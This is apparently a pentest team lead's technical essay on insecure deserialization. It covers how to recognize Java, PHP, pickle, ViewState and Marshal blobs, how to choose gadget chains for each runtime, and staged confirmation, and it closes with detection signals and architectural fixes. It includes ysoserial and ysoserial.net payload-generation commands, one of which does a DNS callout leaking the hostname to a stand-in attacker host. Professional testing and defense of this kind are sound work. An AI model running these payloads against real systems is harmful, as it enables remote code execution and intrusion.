# Deserialization: recognize the blob, then choose the chain

AC ED 00 05. Four magic bytes that still open more enterprise doors than any phishing kit I own. Deserialization remains the highest-yield RCE class on enterprise Java and legacy .NET estates, and it almost never announces itself: no injection string, no reflection in the response -- just a base64 blob in a cookie, a `Content-Type: application/x-java-serialized-object` header, a ViewState in a hidden field, a message on a queue, a cache entry in Redis. Recognition is the skill that finds the surface; gadget-chain construction is the skill that monetizes it. The teams that fail at this class fail at the first half: they do not know what serialized data looks like, so the surface is invisible to them no matter how many payloads they own. My thesis after a decade of these engagements: deserialization is not a bug in one line of code, it is an architecture that lets the attacker choose which classes your process loads -- and every new gadget catalog just multiplies the value of that architectural mistake.

## Recognition: the inventory of serialized surfaces

Learn the magic bytes and the shapes, because each format has a distinct signature that survives encoding. Java serialization starts `AC ED 00 05` (base64 `rO0AB`) and appears in cookies, session stores, remoting headers (`JSESSIONID`-adjacent blobs, `JMX`, RMI over 1099), and occasionally URL parameters on legacy portals. PHP serialization is human-readable -- `O:8:"stdClass":1:{s:4:"name";s:5:"admin";}` -- and turns up in session cookies on custom session handlers and form blobs passed to `unserialize()`. Python pickle carries its own protocol markers and appears in Flask-signed cookies that wrap pickles (a double finding: the pickle is RCE, the signature is forgeable if the `SECRET_KEY` is weak), Celery/RQ job payloads, and cache entries. .NET ViewState is the big one: base64 in `__VIEWSTATE`, whose exploitability depends entirely on the `<machineKey>` `validationKey`/`decryptionKey` and `validation`/`decryption` attributes in `web.config` or machine.config. Ruby Marshal starts `04 08` and lives in cache stores and sidekiq-style payloads. Each format has a decoder -- `SerializationDumper`, `phpggc -i`, Python's `pickletools.dis` -- and decode-and-inspect before you ever fire a payload, because the class names inside the blob are the application's library inventory, and that inventory tells you which gadget families are plausible. I watched a team fire a Java collections gadget at an app using none of those libraries, trip the EDR, and lose the engagement's covertness for nothing. Weeks of work, spent on a payload the classpath could never run.

```
# decode-and-inspect before any payload: the blob is the library inventory
python3 -m pickletools.dis payload.pkl
echo 'rO0AB...' | base64 -d | xxd | head -20          # Java: expect aced0005
phpggc -i                                              # enumerate PHP gadget chains
ysoserial.net -g ObjectDataProvider -f JsonSerializer -c "id" -o base64
```

## Gadget-chain methodology per runtime

Java: the working method is matching the classpath, not spraying chains. From the decoded blob, identify the library versions actually present, select the gadget family that exists in that classpath (Commons-Collections 3.x versus 4.x, Commons-Beanutils, Spring's `AbstractPointcutAdvisor` family, Hibernate, Groovy), and test with a DNS-only or time-delay payload before anything that executes commands. `ObjectInputStream`'s behavior on unexpected classes is itself informative -- `ClassNotFoundException` messages name the classes that failed to resolve, which is a classpath oracle in both directions.

```
# stage 1: DNS-only proof of the chain before any command execution
java -jar ysoserial.jar CommonsCollections6 'ns $(hostname).oob.attacker.tld' > p.bin
```

PHP: the phpggc catalog maps frameworks to gadget chains, and the injection point is usually a cookie or form value passed to `unserialize()`; POP-chain selection follows the same inspect-then-choose logic, and `phar://` metadata deserialization extends the surface to any filesystem function touching an attacker-supplied phar. Python: pickle means code execution unless deserialization is restricted to safe primitives -- `pickle.loads` on anything network-reachable is a design failure, and the interesting question is always where the pickle crosses from one trust zone into another; cache stores and job queues are the usual answers. .NET: ViewState exploitation is configuration-driven -- when `enableViewStateMac` is false (rare now but real on legacy farms), when the `machineKey` is leaked or set identically across a web farm (a classic scaling shortcut that turns one leaked key into every server), or on old .NET Framework with `validation="MD5"`, a crafted ViewState yields code execution via `ObjectStateFormatter`; `ysoserial.net -g ViewState -p NDMachineKey`-style generation with a known key is the tooling path, and a signed-only (MAC-enabled but unencrypted) ViewState on a known-key farm is a different finding than an encrypted one on current runtimes.

## Where the blobs travel

Recognition extends past HTTP. Message queues carrying serialized job payloads (ActiveMQ's `ObjectMessage` class of broker-side deserialization, RabbitMQ pickle payloads, Kafka's default Java serialization), cache layers (Memcached and Redis entries holding pickles), replication channels, backup archives, and admin interfaces that "export/import" state all move blobs between systems that were never meant to inspect them. The uncomfortable fact about those channels: they are authenticated by network position, not by cryptography, so any foothold that reaches the network segment inherits the deserialization trust. That is why deserialization shows up disproportionately in internal-network engagements and in chained web findings -- an SSRF or traversal that reaches an internal Java service with serialized endpoints is worth more than the same bug in isolation, and ADB/Java deserialization behind a load balancer is the classic internal pivot. When you map a network, map the serialized protocols as privileged ones and treat their exposure as authentication-bearing surface.

## The report-grade confirmation standard

What makes a deserialization finding survive triage is the same discipline as any injection class: prove the chain in stages, and keep every stage reversible. My confirmation sequence: decode the blob and document the format and the classes it names; send a DNS-only or time-delay variant of the chosen gadget and capture the callback; only then execute a command whose output is visible and harmless (`id`, `hostname`, a file listing). Record the exact payload bytes, the tool version, and the classpath assumptions in the report, because the fix verification is a replay, and a replay that fails on the wrong library version is a false negative the client will believe. And stage the impact honestly: a DNS callback on an internal-only queue is a different finding than the same callback on an internet-facing portal, and the severity must follow the reachability, not the gadget's name.

## Detection, forensics, and why this class persists

Defenders mis-prioritize this class because it produces no exploit-shaped traffic: the payload looks like a large cookie or a normal POST body, IDS signatures for gadget class names are brittle, and the execution happens inside a legitimate process (`java.exe` spawning `cmd.exe` is the EDR signal, not the network packet). That asymmetry is the attacker economics -- no file drops, no suspicious binary, just a blob the application itself decodes. What remains observable when the attack succeeds is process behavior plus the blob itself:

| Signal | Telemetry | Meaning | Noise |
|---|---|---|---|
| `rO0AB`/`aced0005` in cookie or body | WAF body inspection, proxy logs | Java deserialization surface found | medium |
| Exception naming gadget classes | app error log, `ClassNotFoundException` | chain probing | low |
| JVM/W3WP spawning shell interpreters | Sysmon Event ID 1, parent-child chain | successful chain execution | very low |
| Outbound DNS from app tier after blob | Sysmon Event ID 3, DNS logs | DNS-only chain proof | low |
| ViewState without MAC or on known key | config audit, `enableViewStateMac=false` | standing exploitability | none |
| Serialized POSTs to internal service | internal traffic capture | deserialization trust crossing | low |

The durable defense is architectural, not signature-based: never deserialize data that crossed a trust edge in a format that instantiates classes; move to JSON or protobuf for anything network-reachable; pin and rotate .NET machineKeys per-farm; use Java look-ahead filtering (`ObjectInputFilter` with explicit allowlists, available since JDK 9 and backported) as a migration-period compensating control; and treat serialization formats as RPC, with the same authentication and schema discipline. The persistent reality is that deserialization survives because the fix is a migration, and migrations lose to deadlines -- meanwhile the gadget catalogs only grow.

The recognition gap, seen once: on a telecom-sector engagement the client's remediation team closed the web-facing deserialization cookie and reported the class remediated -- the callback that still fired came from a Celery worker whose *result* payload was a pickle, fed by a job queue reachable from the internal segment. The surface inventory -- every place a blob crosses a trust edge -- is the actual finding, not the one cookie you happened to find.

Deserialization is not a bug in one line of code -- it is an architecture that lets the attacker choose which classes your process loads, and until that architecture changes, every new gadget is a key you already handed out.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
